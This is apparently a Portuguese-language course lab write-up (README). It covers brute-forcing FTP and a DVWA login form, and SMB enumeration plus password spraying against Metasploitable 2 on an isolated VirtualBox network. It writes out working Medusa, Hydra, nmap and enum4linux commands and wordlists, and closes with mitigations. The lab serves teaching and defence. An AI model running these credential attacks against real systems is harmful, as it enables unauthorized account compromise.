# Cybersec_DIO

Projeto prático de cibersegurança com Kali Linux, Medusa e Metasploitable 2 (VirtualBox em rede host-only). Simulação documentada de ataques de força bruta em FTP, formulário web (DVWA) e password spraying em SMB com enumeração de usuários, incluindo wordlists, comandos, validação de acessos e medidas de mitigação.

> [!IMPORTANT]
> Todos os testes foram executados **exclusivamente em ambiente controlado** (rede *Host-Only* no VirtualBox), entre máquinas virtuais próprias e propositalmente vulneráveis.
>
---
## 1. Configuração do Ambiente (VirtualBox)
| VM                   | Função                                    | Interface de Rede                | Exemplo de IP   |
| :------------------- | :---------------------------------------- | :------------------------------- | :-------------- |
| **Kali Linux**       | Atacante (`medusa`, `nmap`, `enum4linux`) | *Host-Only Adapter* (`vboxnet0`) | `192.168.56.102` |
| **Metasploitable 2** | Alvo (FTP, DVWA e SMB)                    | *Host-Only Adapter* (`vboxnet0`) | `192.168.56.103` |

### Passos no VirtualBox
1. Acesse **Ferramentas → Rede → Redes Exclusivas de Hospedeiro (Host-Only)** e confirme a sub-rede `192.168.56.0/24`.
2. Em **ambas as VMs**, configure o **Adaptador 1** como **Placa em modo exclusivo de hospedeiro (Host-Only)**.
3. Valide a conectividade a partir do Kali Linux:
Vá em Ferramentas → Rede → Redes Exclusivas de Hospedeiro (Host-Only) e confirme a rede 192.168.56.0/24 (com DHCP ativo ou IP estático).
Nas configurações de ambas as VMs, defina o Adaptador 1 como Placa em modo exclusivo de hospedeiro (Host-Only).

```bash
ifconfig
```

#### Resultado Kalinux

<img width="1732" height="630" alt="image" src="https://github.com/user-attachments/assets/4e10ba98-ce84-439a-aa1f-a07913397601" />

#### Resultado Metasploitable2

<img width="721" height="317" alt="image" src="https://github.com/user-attachments/assets/88b5aa32-f981-4485-adfb-d30de81b8eb7" />

---
## 2 Criando Wordlists
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
## 3. Brute-Force Attack com Medusa + Validação no FTP

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M ftp -t 6
```
**Validação de acesso:**
```bash
ftp 192.168.56.103
```
*(Usuário:mfsadmin e Senha:mfsadmin)*
<img width="1360" height="747" alt="image" src="https://github.com/user-attachments/assets/c0cace68-2ee9-4efa-bde0-cad80460183d" />

---
## 4. Brute-Force Attack em Formulário Web (DVWA)

Página alvo: `http://192.168.56.103/dvwa/login.php`

### Comando do Medusa

```bash
medusa -h 192.168.56.103 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
> [!NOTE]
> Durante o laboratório, precisei refazer esta etapa em outro terminal e a primeira tentativa acabou retornando falso positivo em todas as combinações (por diferença de sintaxe e na string de erro `Login failed` vs. `Login Failed `). Para validar o cenário, repeti o teste com o **Hydra**, que identificou corretamente o usuário e a senha.

<img width="1742" height="665" alt="image" src="https://github.com/user-attachments/assets/7a56d938-18aa-485f-a71d-2cda5ad5d3e8" />

### Validação com Hydra
```bash
hydra -L users.txt -P pass.txt 192.168.56.103 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" 
```
<img width="960" height="732" alt="image" src="https://github.com/user-attachments/assets/80306d99-4b49-4efc-94be-b280a28d4b88" />

---
## 5. Enumeração e Password Spraying no SMB

### Mapeamento de serviços ativos

```bash
nmap -sV 192.168.56.103
```
<img width="937" height="630" alt="image" src="https://github.com/user-attachments/assets/96d09124-ce67-4fbd-87a1-63c5dae5b2f0" />

Portas alvos identificadas: 21/ftp (vsFTPd 2.3.4), 80/http (Apache), 139/445 (Samba smbd).
### Enumeração inicial com `enum4linux`

```bash
enum4linux -a 192.168.56.103 | tee enum4_output.txt
```
### Principais achados observados no laboratório

| Item                             | Resultado observado                                    |
| :------------------------------- | :----------------------------------------------------- |
| **Domínio / Workgroup**          | `WORKGROUP`                                            |
| **Sessão nula (*Null Session*)** | Permitida (`username ''`, `password ''`)               |
| **Serviço / SO**                 | `Samba 3.0.20-Debian`                                  |
| **Compartilhamento acessível**   | `//192.168.56.103/tmp` (`Mapping: OK`, `Listing: OK`)  |
| **Compartilhamentos negados**    | `print$`, `opt`, `ADMIN$` (`DENIED`)                   |
| **Usuários enumerados**          | 35 contas no total (maioria contas de serviço/sistema) |

Contas com **RID alto** (acima de `0xbb8` = 3000) e contas relevantes para os testes:
- `msfadmin` (`rid:[0xbb8]`) — conta padrão do Metasploitable 2
- `user` (`rid:[0xbba]`) — conta de usuário comum
- `service` (`rid:[0xbbc]`) — conta de serviço
- `root`, `postgres`, `ftp` (relevantes dependendo do serviço testado)
  
#### Extração automática dos usuários do `enum4_output.txt`

```bash
grep '^user:\[' enum4_output.txt | sed -E 's/^user:\[([^]]+)\].*/\1/' | sort -u > ~/dio-medusa-lab/wordlists/smb_users.txt
cat ~/dio-medusa-lab/wordlists/smb_users.txt
```
```bash
echo -e "123456\nmsfadmin\nWelcome123\npassword" > senhas_spray.txt
```

> [!NOTE]
> A permissão de sessão nula (`''`/`''`) no Samba permitiu listar contas e compartilhamentos sem autenticação. Na mitigação, recomenda-se configurar `restrict anonymous = 2` e `map to guest = never`.

#### Contas de usuário enumeradas:

A maioria são contas internas de sistema/serviço (bin, daemon, sys, www-data, sshd, postfix, etc.). Para o laboratório, vale priorizar as contas com RID alto (criadas para uso/aplicação, acima de 0xbb8 = 3000) e algumas contas administrativas/de serviço:

msfadmin (rid:[0xbb8]) — conta padrão do Metasploitable 2
user (rid:[0xbba]) — conta de usuário comum
service (rid:[0xbbc]) — conta de serviço
root, postgres, ftp (relevantes dependendo do serviço testado)

### Execução do *Password Spraying* no SMB



```bash
medusa -h 192.168.56.103 \
  -U wordlists/smb_users.txt \
  -p "msfadmin" \
  -M smbnt -t 2
```
<img width="902" height="742" alt="image" src="https://github.com/user-attachments/assets/f405a697-e891-4179-97f8-feba9d08a672" />
 senha 
2026-12-20 01:46:24 ACCOUNT FOUND: [smbnt] Host: 192.168.56.103 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
 validação
 <img width="816" height="452" alt="image" src="https://github.com/user-attachments/assets/9be20af1-7ba6-488a-a1b0-04237404bb50" />

Recomendações de Mitigação

| Serviço / Vetor                      | Medidas de Defesa Recomendadas                                                                                                                                                                                      |
| :----------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **FTP (`21/tcp`)**                   | Substituir por **SFTP/FTPS**; desabilitar login anônimo; adotar chaves SSH; limitar tentativas com `fail2ban`.                                                                                                      |
| **Formulário Web / DVWA (`80/tcp`)** | Aplicar *rate limiting* por IP e por conta; bloqueio temporário (*account lockout*); **MFA/2FA**; CAPTCHA adaptativo; *tokens* anti-CSRF; mensagens de erro genéricas; *hash* seguro (**Argon2id** ou **bcrypt**).  |
| **SMB (`139/445/tcp`)**              | Desabilitar SMBv1; bloquear sessões nulas (`restrict anonymous = 2`, `map to guest = never`); restringir a porta `445/tcp` por firewall/VLAN; monitorar falhas repetidas em múltiplas contas (*password spraying*). |

## 7. Aprendizados e Conclusão

- **Enumeração reduz esforço:** identificar usuários válidos com `enum4linux` evita tentativas desnecessárias e torna os testes muito mais direcionados.
- **Atenção a falsos positivos:** no ataque a formulários web, uma única diferença na string de falha (`Login Failed ` vs. `Login failed`) pode comprometer todo o resultado — validar com mais de uma ferramenta ajuda a confirmar os achados.
- **Defesa em profundidade:** credenciais fracas, ausência de *rate limiting* e permissões anônimas abertas ampliam drasticamente a superfície de ataque; combinar políticas de senhas fortes, MFA e monitoramento reduz esse risco.

